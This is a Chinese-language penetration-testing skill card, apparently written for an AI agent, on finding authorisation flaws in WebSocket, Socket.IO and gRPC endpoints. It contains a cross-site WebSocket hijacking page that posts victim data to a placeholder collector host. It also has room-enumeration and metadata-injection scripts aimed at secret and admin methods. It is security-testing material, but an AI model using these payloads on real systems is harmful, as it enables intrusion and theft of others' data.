---
name: websocket-grpc
aliases: ["101切换协议之后怎么搞", "socket.io那个接口怎么测", "50051端口grpc怎么打"]
description: >-
  实时接口（WebSocket / Socket.IO / gRPC / gRPC-Web）工序卡。触发：响应 `101 Switching Protocols`；
  前端 JS 里有 `new WebSocket(`、`wss://`、`socket.io`、`EIO=4`、`sockjs`；端口 50051/9090 且
  `content-type: application/grpc`；出现 `grpc-status`、`application/grpc-web+proto`、`POST /pkg.Service/Method`；
  消息里有 `room`/`channel`/`topic`/`subscribe`/`join`。
  产出：握手到底要不要鉴权、能不能订到别人的房间、gRPC 反射能不能调内部方法，三条分开给结论。
group: http
chain_stage: ② 互联网资产权限·实时接口
absorbed:
  - websocket-pentest
  - websocket-security-testing
  - hunt-websocket
  - grpc-reflection-hunt
  - hunt-grpc
version: 1.0.0
---

# WebSocket 与 gRPC 实时接口

## 一、触发信号

- 响应 `101 Switching Protocols`，或头里有 `Upgrade: websocket` / `Sec-WebSocket-Accept`。
- 前端 bundle 命中：`new WebSocket(`、`wss://`、`/socket.io/?EIO=4`、`sockjs-node`、`/ws`、`/notify`、`/chat/ws`、`/hall/ws`、`/game/ws`。
- gRPC 指纹：`content-type: application/grpc`、`grpc-status`、`grpc-message`、强制 HTTP/2（ALPN `h2`）、帧以 `00 00 00 00 00` 开头；gRPC-Web/gateway 则是 `application/grpc-web+proto`、`POST /<pkg>.<Service>/<Method>` 带 JSON。
- 消息语义里有 `room`、`channel`、`topic`、`subscribe`、`join`、`uid`、`token`，且 ID 是自增或短 UUID；断线重连用 `?token=` 或 `Sec-WebSocket-Protocol` 带票（票可能进日志/Referer）。

## 二、判据（四档，三条线分开判）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `ws-grpc-confirmed` | 三选一：① WS 握手**无鉴权**（不带 Cookie/Token 拿到 101 且收到业务消息，不是心跳/公告）；② 低权 token 订到他人房间并收到**他人数据**（消息含他人 uid/手机号/订单），可重复；③ gRPC 反射列出 service 且能调用**无鉴权**的内部方法返回数据 | 端点 URL、握手原始头、订阅帧原文、他人字段样例、gRPC 方法全名与响应 |
| `ws-grpc-unverified` | 101 成功、能发能收，但只拿到自己的数据或 echo/心跳；gRPC 只回 `Unimplemented(12)`（仅证明传输存在） | 为什么不算越权 |
| `ws-grpc-hint` | 端点存在但 401；token 在 query/子协议里（可能从 Referer/日志泄露）；反射关闭但 gateway JSON 路径存在；房间 ID 不可枚举 | 卡在哪一环 |
| `false-positive` | 101 是公开广播（行情/公告，任何人本就该收到）；gRPC reflection 开着但所有方法都要认证；`Health/Check` 返回 `SERVING`（只证明存活）；Socket.IO 的 `40` 只是连接确认；WS 首帧先放行后才校验 token（后续业务全 401） | 排除原因（写明是哪一条） |

**硬门槛**：101 本身不算漏洞，必须落到「拿到他人数据」或「无票业务方法成功」。gRPC 上 `Unimplemented` 只证明传输；反射列出 service 是 L2 门票，能调通无票方法才是 `confirmed`。

## 三、命令

### 3.1 端点发现（从 JS 里掏，别猜）

```bash
export T=<TARGET>
curl -sS "https://$T/js/app.js" | grep -oE 'wss?://[^"'"'"' ]+|"[^"]*(/ws|/socket\.io|/notify|/chat|/hall|/rt)[^"]*"' | sort -u
for p in /ws /socket.io /notify /chat/ws /hall/ws /game/ws /rt /push /sockjs; do printf '%-14s ' "$p"; curl -sS -o /dev/null -m 6 -w '%{http_code} %{content_type}\n' "https://$T$p"; done
```

### 3.2 握手鉴权三发对照（无票 / 有票 / 坏票）

curl 不支持 `ws://` scheme，用 `https://` + Upgrade 头就能看到 101 或 401：

```bash
export T=<TARGET>; export EP=/ws
for tok in "" "<TOKEN>" "bad-token"; do printf '%-12s ' "[${tok:0:8}]"; curl -sS -i -o - --http1.1 -m 8 \
  -H "Connection: Upgrade" -H "Upgrade: websocket" -H "Sec-WebSocket-Version: 13" \
  -H "Sec-WebSocket-Key: $(openssl rand -base64 16)" -H "Origin: https://<COLLAB>" \
  ${tok:+-H "Cookie: session=$tok"} "https://$T$EP" 2>&1 | head -4 | tr -d '\r'; sleep 1; done
```

读法：无票也 101 → 大概率无鉴权（继续发业务帧验证）；有票 101、无票 401 → 鉴权正常，转 §3.5 房间越权。

### 3.3 连上并发业务帧（wscat / websocat）

```bash
npm i -g wscat
wscat -c "wss://<TARGET>/ws" -H "Cookie: session=<TOKEN>"
# 交互里发：{"action":"subscribe","room":"hall"} / {"action":"history","room":"<ROOM_ID>","limit":50}
printf '%s' '{"action":"subscribe","room":"hall"}' | websocat -n1 -H "Cookie: session=<TOKEN>" "wss://<TARGET>/ws"
```

### 3.4 Socket.IO 双通道（polling 与 websocket 鉴权常不一致）

```bash
export T=<TARGET>
curl -sS "https://$T/socket.io/?EIO=4&transport=polling" | head -c 200; echo
wscat -c "wss://$T/socket.io/?EIO=4&transport=websocket&sid=<SID>"   # 帧：42["subscribe",{"room":"hall"}] → 42["message",{...}]
```

### 3.5 房间/频道越权脚本（判据核心）

```python
#!/usr/bin/env python3
# ws_room.py <wss_url> <token> <room_json_list>
import asyncio, json, ssl, sys, websockets
URL, TOK, ROOMS = sys.argv[1], sys.argv[2], json.loads(sys.argv[3])
async def probe(room):
    hdr = {"Cookie": "session=" + TOK, "Origin": "https://<TARGET>"}
    async with websockets.connect(URL, extra_headers=hdr, ssl=ssl.create_default_context(), open_timeout=10) as ws:
        await ws.send(json.dumps({"action": "subscribe", "room": room}))
        got = []
        try:
            for _ in range(5): got.append(await asyncio.wait_for(ws.recv(), timeout=8))
        except asyncio.TimeoutError: pass
        print(room, "->", len(got), "msgs", (got[0][:180] if got else ""))
async def main():
    for r in ROOMS:
        try: await probe(r)
        except Exception as e: print(r, "ERR", e)
asyncio.run(main())
```

```bash
python3 ws_room.py "wss://<TARGET>/ws" "<LOW_PRIV_TOKEN>" '["1","2","1001","hall","admin","private-1"]'
```

判据：低权 token 在某房间收到含**别人 uid/手机号/订单号**的消息 → `confirmed`；只收到自己的或系统广播 → `unverified`。房间 ID 先从自己账号的 `/api/rooms`、历史消息、`localStorage` 收集，别盲爆（UUID 爆不出来还制造噪声）。

### 3.6 CSWSH（跨站 WebSocket 劫持：握手不校验 Origin）

```html
<script>
const ws = new WebSocket('wss://<TARGET>/ws');
ws.onopen = () => ws.send(JSON.stringify({action:'history', room:'<ROOM>', limit:50}));
ws.onmessage = e => fetch('https://<COLLAB>/x', {method:'POST', mode:'no-cors', body: JSON.stringify({len: String(e.data).length, data: String(e.data).slice(0, 50000)})});
</script>
```

判据：受害者访问该页后 collector 收到业务数据 → 握手不校验 Origin，`confirmed`（会话面）。若服务端拒非白名单 Origin，换成 `Origin: https://<TARGET>` 再试，确认是 Origin 校验而非 token。

### 3.7 gRPC：反射（`ServerReflectionInfo`）→ 描述 → 无票调用

```bash
export G=<TARGET>:50051
grpcurl -plaintext "$G" list                     # 反射开启才有输出
grpcurl -plaintext "$G" describe <pkg.Service>   # 拿方法名与消息结构
grpcurl -plaintext -d '{}' "$G" <pkg.Service>/<Method>
grpcurl -plaintext -H "authorization: Bearer <TOKEN>" -d '{}' "$G" <pkg.Service>/<Method>   # 带票对照
grpcurl -insecure -d '{}' "<TARGET>:443" list    # TLS 端口
while read -r s; do echo "$s => $(grpcurl -plaintext "<TARGET>:50051" list "$s" 2>&1 | head -1)"; done <services.txt   # 反射关时按清单试
```

gRPC 全是 404 时先查 HTTP/2 前置：`curl -sS -o /dev/null -w '%{http_code} %{http_version}\n' --http2-prior-knowledge "https://<TARGET>/"`，以及 `openssl s_client -alpn h2 -connect "<TARGET>:443" | grep ALPN`。

### 3.8 gRPC-Web / gateway JSON 转码（反射关着也能打）

```bash
export T=<TARGET>
curl -sS -X POST "https://$T/<pkg>.Service/<Method>" -H 'Content-Type: application/json' -H 'X-Grpc-Web: 1' -d '{}' | head -c 400; echo
# 二进制帧：首字节 0（未压缩）+ 4 字节大端长度 + protobuf
python3 -c "import struct,sys;m=b'';sys.stdout.buffer.write(b'\x00'+struct.pack('>I',len(m))+m)" > req.bin
curl -sS -X POST "https://<TARGET>/<pkg>.Service/<Method>" -H 'Content-Type: application/grpc-web+proto' --binary-data @req.bin | xxd | head -20
```

### 补充：hunt-websocket 的可执行细节

**socket.io 的 namespace 是协议包，不是 URL 参数**（本卡 §3.4 只到 sid，没讲 namespace）

```text
40/admin,                     ← 4=Engine.IO MESSAGE, 0=socket.io CONNECT, /admin, = namespace
40/admin,{"sid":"..."}        ← 服务端接受（低权能进 /admin 就是洞）
44/admin,{"message":"..."}    ← 服务端拒绝
42/admin,["join",{"room":"user_999_private"}]   ← 进 namespace 后发 EVENT 加入房间
```

- `?EIO=4&transport=websocket&nsp=/admin` 这种写法**会被静默忽略**，你连的其实是 root namespace——「以为测了 /admin」是最常见假阴性。
- 判据要区分「连上 namespace（`40` ack）」与「收到 `42` 事件帧里的他人数据」；只有后者算成立，空 namespace 的 40 什么都不证明。

**`sid` 伪造探测（会话固定/劫持面）**

```bash
curl -s "https://<TARGET>/socket.io/?EIO=4&transport=polling&sid=<FAKE_OR_VICTIM_SID>"
# 400 "Session ID unknown" = 正常；200 且恢复出别人的流 = bug
```

**握手层的 Upgrade smuggling（注意：不是帧走私）**——WS 建立后所有内容是 WS 帧，代理不会再当 HTTP 解析，所以往 wscat 里粘 `GET /admin HTTP/1.1` 毫无作用；要看的是**握手之前**：

- A：`Sec-WebSocket-Version: 777`（源站应回 `426`），看代理是否仍然隧道转发；
- B：`Upgrade: websocket` 配 `Connection: keep-alive`（不一致），看谁按谁的语义处理；
- C：101「成功」后在同一连接上夹带第二个请求体，再发正常请求看是否 desync。

手工只做单个变量对照，成套用例用 Burp 的 **HTTP Request Smuggler**（自带 WS-upgrade 测试）；判定同经典走私：时间/差分探针 + 真实影响 + OAST 收到回调，单次可疑响应不算。

**帧级篡改（金融/游戏面）**：在 Burp WebSockets history 里改 `{"price":100}`→`{"price":0.01}`、`{"amount":1}`→`{"amount":9999}`、`{"userId":123}`→`{"userId":1}`，**必须回到 REST/订单接口或新开一条 socket 确认服务端真落了**——UI 把你的帧乐观回显回来是回声，不是证据。无 per-message auth 同理：无 Cookie 发 `{"type":"getUserData","userId":1}`、低权发 `deleteUser`，要有可验证副作用（删掉测试用户、返回 secret config），「被接受但静默丢弃」不算。

**工具与取证**：`npm i -g wscat`、`brew install websocat`（`-n1` 发一帧就退）；帧历史用 Burp MCP `get_proxy_websocket_history` 枚举，CSWSH/走私的出网证明用 Collaborator（`generate_collaborator_payload` → `get_collaborator_interactions`）。

### 补充：hunt-grpc 的可执行细节

**指纹（两发就能定，别急着上 grpcurl）**

```bash
echo | openssl s_client -alpn h2 -connect <TARGET>:443 2>/dev/null | grep -i "ALPN.*h2"
curl -s --http2-prior-knowledge -X POST "http://<TARGET>:9090/x.Y/Z" -H 'content-type: application/grpc' -o /dev/null -D - | grep -i grpc-status
curl -s --http2 -X POST "https://<TARGET>/grpc.health.v1.Health/Check" -H 'content-type: application/grpc-web+proto' -o /dev/null -D - | grep -i 'grpc-status\|content-type'
```

任意乱路径也回 `grpc-status: 12 (UNIMPLEMENTED)` ⇒ 该端口后面是 gRPC（或 gateway/Envoy），但**只是传输证据**，不是洞。

**反射目录要按关键词筛，不要整份读完**

```bash
for SVC in $(grpcurl -plaintext <TARGET>:50051 list); do echo "== $SVC =="; grpcurl -plaintext <TARGET>:50051 list "$SVC"; done | tee grpc-catalog.txt
grep -iE 'admin|internal|debug|secret|impersonate|exec|migrate|reset|delete' grpc-catalog.txt
grpcurl -plaintext <TARGET>:50051 describe .admin.DeleteUserRequest      # 拿消息字段名再编 payload
```

**皇冠：edge 认证 + 后端信任代理注入的 metadata（必须两边都测）**

```bash
for H in "x-user-id: 1" "x-authenticated-user: admin" "x-tenant-id: 0" "x-internal-request: true" \
         "x-forwarded-for: 127.0.0.1" "x-envoy-internal: true" "grpc-internal-encoding-request: true"; do
  echo "== $H =="; grpcurl -plaintext <TARGET>:50051 -H "$H" -d '{}' internal.InternalService/GetSecrets 2>&1 | head -3
done
# -bin 元数据走私：中间件常只查文本 metadata
grpcurl -plaintext <TARGET>:50051 -H "auth-token-bin: $(printf admin|base64)" -d '{}' admin.AdminService/GetConfig
```

只在自己绕过端口上打通不算数——**要证明公共代理会把你注入的 `x-user-id` 原样转给后端**，那才是真实可达的越权。

**反射关着也能打（三条路）**

```bash
# ① 描述符泄露
for P in proto api/proto swagger.json openapiv2 service.swagger.json descriptor.pb; do
  printf '%-24s ' "$P"; curl -s -o /dev/null -w '%{http_code}\n' "https://<TARGET>/$P"; done
# ② 源码/registry 泄露 → 重建描述符集
gh search code --owner "<ORG>" 'service ' filename:.proto --limit 20
protoc --descriptor_set_out=bundle.bin --include_imports -I proto/ proto/*.proto
grpcurl -protoset bundle.bin -plaintext <TARGET>:50051 list
# ③ 转码面直接打 JSON（grpc-gateway / Envoy / Connect）
curl -s -X POST "https://<TARGET>/v1/admin/users:list" -H 'content-type: application/json' -d '{}'
curl -s -X POST "https://<TARGET>/admin.AdminService/ListUsers" -H 'content-type: application/json' -d '{}'
curl -s "https://<TARGET>/user.UserService/GetUser" -H 'content-type: application/grpc-web+json' -H 'x-grpc-web: 1' -d '{"user_id":1}'
curl -s "https://<TARGET>/user.UserService/GetUser" -H 'content-type: application/json' -H 'connect-protocol-version: 1' -d '{"user_id":1}'
```

二进制帧要真构造（别手糊）：`protoscope -s <<<'1: 1' > msg.bin` → 帧 = `00`(未压缩) + 4 字节大端长度 + protobuf，再 `--data-binary @frame.bin`。转码路由常与内部 gRPC 面共用同一后端——一旦它暴露 `AdminService` 或省掉了客户端本该带的鉴权，就是**外部可达**的越权。

**判据与假阳性**：`grpc-status: 0` 且有敏感数据 = 命中；`16 Unauthenticated` / `7 PermissionDenied` = 鉴权在生效，直接关掉这条候选；反射开着但方法全要票 = 只是设计选择，不报；内网明文 gRPC（无 TLS）只在公网可达时才算。

**Rapid Reset（CVE-2023-44487）别用压测工具证**：`h2load`/`ghz` 是吞吐基准器，没有 HEADERS + 立即 RST_STREAM 的交错模式，证不了；优先**版本匹配**——`curl -sI --http2 https://<TARGET>/ | grep -i '^server:'`，已缓解版本：nghttp2 ≥ 1.57.0、Envoy ≥ 1.27.1/1.26.5/1.25.10/1.24.11、grpc-go ≥ 1.56.3/1.57.1/1.58.3、含 2023-10 修复的 Go net/http。

### 补充：offensive-api-security 的可执行细节

> 源卡 `hermes-skills/security/offensive-api-security/SKILL.md`（19822 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**WebSocket Security Testing**

```bash
# Origin validation testing with websocat
websocat -H "Origin: https://evil.example.com" "wss://target.example.com/ws/chat"
websocat "wss://target.example.com/ws/chat"  # no origin
websocat -H "Origin: https://subdomain.target.example.com" "wss://target.example.com/ws/chat"
```

**OWASP API Top 10 2023 -- BOLA and IDOR**

```http
GET /api/v1/users/1001/orders HTTP/1.1
Authorization: Bearer eyJhbGciOi...user_a_token
Host: target.example.com
```

**REST Verb Tampering and Content-Type Switching**

```bash
# Verb tampering: test all methods against a restricted endpoint
for method in GET POST PUT PATCH DELETE OPTIONS HEAD TRACE; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$method" -H "Authorization: Bearer $TOKEN" \
    "https://target.example.com/api/v1/admin/settings")
  echo "${method} -> HTTP ${code}"
done
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| WS 无鉴权 + 业务消息 | 拉历史消息 → 数据面定级 | `api-data-exfil`、`idor-bola` |
| 房间越权拿到他人数据 | 定级 + 脱敏样本 | `api-data-exfil` |
| CSWSH 拿到会话数据 | 会话复用判定 | `session-token-lifecycle` |
| gRPC 无票内部方法 | 提方法与消息结构 → 全量调用 | `bfla-vertical` |
| 反射关但 gateway JSON 通 | 走 REST 面继续 | `bfla-vertical`、`idor-bola` |
| 只有 101 或 `Unimplemented` | 不升级，记 hint | `evidence-gate` |

## 五、常见假阴性（这几条最容易判成"没洞"）

1. **用 `ws://` scheme 打 curl**：curl 不支持 ws scheme，直接报错就以为端点不存在。要 `https://` + Upgrade 头，或用 wscat/websocat。
2. **不带 `Origin` 就测**：服务端缺 Origin 时可能直接拒，看起来像「要鉴权」，其实是 CSWSH 防护。补 `Origin: https://<TARGET>` 再测。
3. **只测 polling 不测 websocket**：Socket.IO 两条通道鉴权实现常常不一致，polling 要票不代表 websocket 也要。
4. **gRPC 用普通 curl 打**：没有 `--http2-prior-knowledge` 时 ALPN 协商成 h1，全部 404，误判「没有 gRPC」。
5. **反射关闭就判死**：反射关着但 grpc-gateway 的 `POST /pkg.Service/Method` JSON 路径照样能调。
6. **101 成功就判「无鉴权」**：很多实现首帧放行、收到订阅帧才校验 token。必须发一行业务帧再看。
7. **房间 ID 盲爆 / 把公共广播当越权**：UUID 爆不出来还触发风控，先从自己的响应里收集真实 ID；行情、公告、系统通知本就该所有人收到，判据要看到**他人私有字段**（uid/手机号/订单）。

## 六、清理与留痕

- 断开所有长连：`pkill -f websocat; pkill -f wscat`，`ss -tnp | grep <TARGET_IP>` 确认无残留；退出订阅的房间，不在公共频道发测试消息。
- gRPC 只调幂等方法（`Get*`/`List*`/`Describe`）；调用过写方法要还原并记录。
- collector 页面与 `ws_room.py` 输出落卷宗；他人数据只留脱敏摘要 + sha256。
- 报告字段：端点 URL / 握手是否需要票 / 订阅帧原文 / 收到的他人字段 / gRPC 方法全名与响应 / 是否已断开。
- 明确排除：`Rapid Reset`、GOAWAY/SETTINGS 洪泛、任何 HTTP/2 DoS——本卡不做，也不写进报告。

## 七、与相邻卡的分工

- `idor-bola`：WS/gRPC 拿到的是对象级越权数据时，定级口径归那张。
- `bfla-vertical`：gRPC 无票方法、后台方法能否算「管理权限」归那张。
- `jwt-abuse` / `session-token-lifecycle`：票在 query/子协议泄露后能否伪造、CSWSH 拿到的会话能否复用，归这两张。
- `api-docs-delta` / `http-smuggling`：接口契约测绘归 recon 侧、HTTP/2 协议层攻击归走私卡；本卡只做鉴权与越权判定、只读实时接口语义。
